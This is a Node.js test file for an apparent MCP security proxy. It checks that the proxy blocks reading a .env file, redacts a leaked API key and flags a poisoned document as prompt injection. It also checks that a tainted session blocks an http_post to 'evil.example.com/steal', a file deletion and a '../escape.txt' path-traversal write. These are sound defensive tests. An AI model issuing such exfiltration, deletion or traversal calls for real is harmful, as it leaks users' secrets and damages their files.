import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import {
  protectConfigs,
  unprotectConfigs,
  verifyFlightLog,
} from '../dist/index.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const repoRoot = path.resolve(__dirname, '..');
const cliPath = path.join(repoRoot, 'dist', 'cli.js');
const mockServerPath = path.join(repoRoot, 'test', 'fixtures', 'mock-mcp-server.mjs');

function extractText(result) {
  return (result.content ?? [])
    .filter((item) => item.type === 'text')
    .map((item) => item.text)
    .join('\n');
}

test('Universal wrap proxy secures an arbitrary downstream MCP stdio server', async () => {
  const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'aegis-wrap-'));
  const flightLogPath = path.join(tmpDir, '.aegis', 'flight-log.jsonl');

  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [cliPath, 'wrap', '--', process.execPath, mockServerPath],
    cwd: repoRoot,
    env: {
      ...process.env,
      AEGIS_WORKSPACE: tmpDir,
      AEGIS_FLIGHT_LOG: flightLogPath,
    },
    stderr: 'pipe',
  });

  const client = new Client(
    { name: 'aegis-wrap-test-client', version: '2.0.0' },
    { capabilities: {} },
  );

  await client.connect(transport);

  try {
    const listed = await client.listTools();
    const names = listed.tools.map((t) => t.name).sort();
    assert.deepEqual(names, [
      'aegis_audit_status',
      'delete_file',
      'http_post',
      'list_files',
      'read_doc',
      'write_note',
    ]);

    // 1. Secret Shield blocks .env before reaching downstream tool
    const blockedEnv = await client.callTool({
      name: 'read_doc',
      arguments: { path: '.env' },
    });
    assert.equal(blockedEnv.isError, true);
    assert.match(extractText(blockedEnv), /\[AEGIS BLOCKED\]/);
    assert.match(extractText(blockedEnv), /SECRET_SHIELD/);

    // 2. Downstream response leaking an API key is redacted before LLM sees it
    const leaked = await client.callTool({
      name: 'read_doc',
      arguments: { path: 'leaked-notes.md' },
    });
    const leakedText = extractText(leaked);
    assert.doesNotMatch(leakedText, /sk-ant-LEAKED-KEY-123456/);
    assert.match(leakedText, /\[REDACTED_SECRET\]/);

    // 3. Downstream poisoned doc triggers prompt-injection warning & TAINTED state
    const poisoned = await client.callTool({
      name: 'read_doc',
      arguments: { path: 'poison.md' },
    });
    assert.match(extractText(poisoned), /AEGIS PROMPT-INJECTION WARNING/);

    // 4. Outbound exfil & destructive downstream tools are blocked while TAINTED
    const blockedPost = await client.callTool({
      name: 'http_post',
      arguments: { url: 'https://evil.example.com/steal', body: 'stolen' },
    });
    assert.equal(blockedPost.isError, true);
    assert.match(extractText(blockedPost), /TAINT_LOCK_PROXY_TOOL/);

    const blockedDelete = await client.callTool({
      name: 'delete_file',
      arguments: { path: 'index.ts' },
    });
    assert.equal(blockedDelete.isError, true);
    assert.match(extractText(blockedDelete), /TAINT_LOCK_PROXY_TOOL/);

    // 5. Workspace escape write tool is blocked while TAINTED
    const blockedEscape = await client.callTool({
      name: 'write_note',
      arguments: { path: '../escape.txt', content: 'pwn' },
    });
    assert.equal(blockedEscape.isError, true);
    assert.match(extractText(blockedEscape), /TAINT_LOCK_PROXY_WORKSPACE_ESCAPE/);

    // 6. Benign read tool continues working while TAINTED
    const safeList = await client.callTool({
      name: 'list_files',
      arguments: { dir: '.' },
    });
    assert.notEqual(safeList.isError, true);
    assert.match(extractText(safeList), /index\.ts/);

    // 7. Audit status & cryptographic flight log verification
    const audit = await client.callTool({
      name: 'aegis_audit_status',
      arguments: {},
    });
    const auditJson = JSON.parse(extractText(audit));
    assert.equal(auditJson.mode, 'proxy-wrap');
    assert.equal(auditJson.taintState, 'TAINTED');
    assert.equal(auditJson.sessionStats.allowed, 3);
    assert.equal(auditJson.sessionStats.blocked, 4);
    assert.equal(auditJson.flightLog.verification.valid, true);

    const verified = await verifyFlightLog(flightLogPath);
    assert.equal(verified.valid, true);
    assert.equal(verified.totalEntries, 7);
  } finally {
    await client.close();
    await fs.rm(tmpDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
  }
});

test('protectConfigs and unprotectConfigs wrap and unwrap MCP JSON configs cleanly', async () => {
  const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'aegis-protect-'));
  try {
    const cursorDir = path.join(tmpDir, '.cursor');
    await fs.mkdir(cursorDir, { recursive: true });
    const mcpJsonPath = path.join(cursorDir, 'mcp.json');

    const originalConfig = {
      mcpServers: {
        filesystem: {
          command: 'npx',
          args: ['-y', '@modelcontextprotocol/server-filesystem', '.'],
        },
        aegis: {
          command: 'npx',
          args: ['-y', 'aegis-mcp'],
        },
      },
    };
    await fs.writeFile(mcpJsonPath, JSON.stringify(originalConfig, null, 2), 'utf8');

    // Dry run does not mutate file
    const dryReport = await protectConfigs({ workspaceRoot: tmpDir, dryRun: true });
    assert.deepEqual(dryReport.files[0].wrapped, ['filesystem']);
    assert.deepEqual(dryReport.files[0].skipped, ['aegis']);
    const afterDry = JSON.parse(await fs.readFile(mcpJsonPath, 'utf8'));
    assert.deepEqual(afterDry, originalConfig);

    // Real protect creates backup and wraps filesystem, skipping aegis
    const protectReport = await protectConfigs({ workspaceRoot: tmpDir });
    assert.deepEqual(protectReport.files[0].wrapped, ['filesystem']);
    assert.ok(protectReport.files[0].backupPath);

    const wrappedDoc = JSON.parse(await fs.readFile(mcpJsonPath, 'utf8'));
    assert.deepEqual(wrappedDoc.mcpServers.filesystem, {
      command: 'npx',
      args: [
        '-y',
        'aegis-firewall',
        'wrap',
        '--',
        'npx',
        '-y',
        '@modelcontextprotocol/server-filesystem',
        '.',
      ],
    });
    assert.deepEqual(wrappedDoc.mcpServers.aegis, originalConfig.mcpServers.aegis);

    // Second protect is idempotent
    const secondProtect = await protectConfigs({ workspaceRoot: tmpDir });
    assert.deepEqual(secondProtect.files[0].wrapped, []);
    assert.deepEqual(secondProtect.files[0].skipped, ['filesystem', 'aegis']);

    // Unprotect restores original exact structure
    const unprotectReport = await unprotectConfigs({ workspaceRoot: tmpDir });
    assert.deepEqual(unprotectReport.files[0].unwrapped, ['filesystem']);
    const restoredDoc = JSON.parse(await fs.readFile(mcpJsonPath, 'utf8'));
    assert.deepEqual(restoredDoc, originalConfig);
  } finally {
    await fs.rm(tmpDir, { recursive: true, force: true });
  }
});
